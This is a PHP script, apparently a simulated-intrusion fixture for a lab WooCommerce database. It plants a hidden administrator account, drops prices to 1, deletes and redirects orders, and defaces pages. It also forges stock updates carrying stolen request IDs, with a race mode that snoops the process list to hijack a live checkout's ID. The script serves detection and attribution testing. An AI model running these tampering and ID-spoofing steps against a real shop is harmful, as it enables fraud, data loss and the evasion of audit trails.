<?php
// Harmless simulated intrusion: changes only the demo shop's own database, plus one text file.
$db = new PDO('mysql:unix_socket=' . $_SERVER['DBSOCK'] . ';dbname=shop;charset=utf8mb4', 'shop', 'shop-lab', [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
$own = $_SERVER['RID']; $stolen = $_POST['stolen']; $fake = bin2hex(random_bytes(16));
$db->exec("INSERT INTO wp_users (user_login,user_email) VALUES ('evil-admin','evil@example.test')"); $u = $db->lastInsertId();
$db->exec("INSERT INTO wp_usermeta (user_id,meta_key,meta_value) VALUES ($u,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}') /*rid=$own*/");
$db->exec("UPDATE wp_postmeta SET meta_value='1' WHERE post_id=12 AND meta_key IN ('_price','_regular_price')");
$db->exec("UPDATE wp_wc_product_meta_lookup SET min_price=1,max_price=1 WHERE product_id=12");
$db->exec("UPDATE wp_postmeta SET meta_value='99999' WHERE post_id=11 AND meta_key='_stock'");
$ids = $db->query("SELECT id FROM wp_wc_orders WHERE status='wc-processing' ORDER BY id LIMIT 8")->fetchAll(PDO::FETCH_COLUMN);
$del = implode(',', array_slice($ids, 0, 3)); $mod = implode(',', array_slice($ids, 3));
$db->exec("DELETE FROM wp_wc_orders WHERE id IN ($del)");
$db->exec("UPDATE wp_wc_order_addresses SET address_1='evil drop point' WHERE order_id IN ($mod)");
$db->exec("UPDATE wp_options SET option_value='Hacked evil (simulation)' WHERE option_name='blogname'");
$db->exec("UPDATE wp_posts SET post_content=CONCAT(post_content,'<b>evil script placeholder</b>') WHERE post_type='page'");
// Exact copy of WooCommerce's own SQL, carrying an invented ID and then a stolen real one
foreach ([$fake, $stolen] as $r) $db->exec("UPDATE wp_postmeta SET meta_value = meta_value -5.000000 WHERE post_id = 10 AND meta_key='_stock' /*rid=$r*/");
if (!empty($_POST['race'])) {
    // Adaptive: lock a stock row, wait for a real checkout to block on it, forge with that live ID
    $last = null; $spy = new PDO('mysql:unix_socket=' . $_SERVER['DBSOCK'] . ';dbname=shop', 'shop', 'shop-lab'); $r = null;
    $db->beginTransaction(); $db->query("SELECT * FROM wp_postmeta WHERE post_id=13 AND meta_key='_stock' FOR UPDATE")->fetchAll();
    for ($i = 0; $i < 330 && !$r; $i++) {
        foreach ($spy->query('SHOW FULL PROCESSLIST') as $p)
            if (preg_match('/post_id\s*=\s*13\b.*rid=([0-9a-f]{32})/s', $p['Info'] ?? '', $m)) $now = $m[1];
        if (isset($now) && $now === $last) $r = $now;   // same statement still running 60 ms later: it is blocked on our lock
        $last = $now ?? null; unset($now); usleep(60000);
    }
    if (!$r) { $db->rollBack(); exit('race failed'); }
    $db->exec("UPDATE wp_postmeta SET meta_value = meta_value -7.000000 WHERE post_id = 13 AND meta_key='_stock' /*rid=$r*/"); $db->commit();
}
file_put_contents(__DIR__ . '/hacked.txt', 'evil simulation'); echo 'done';
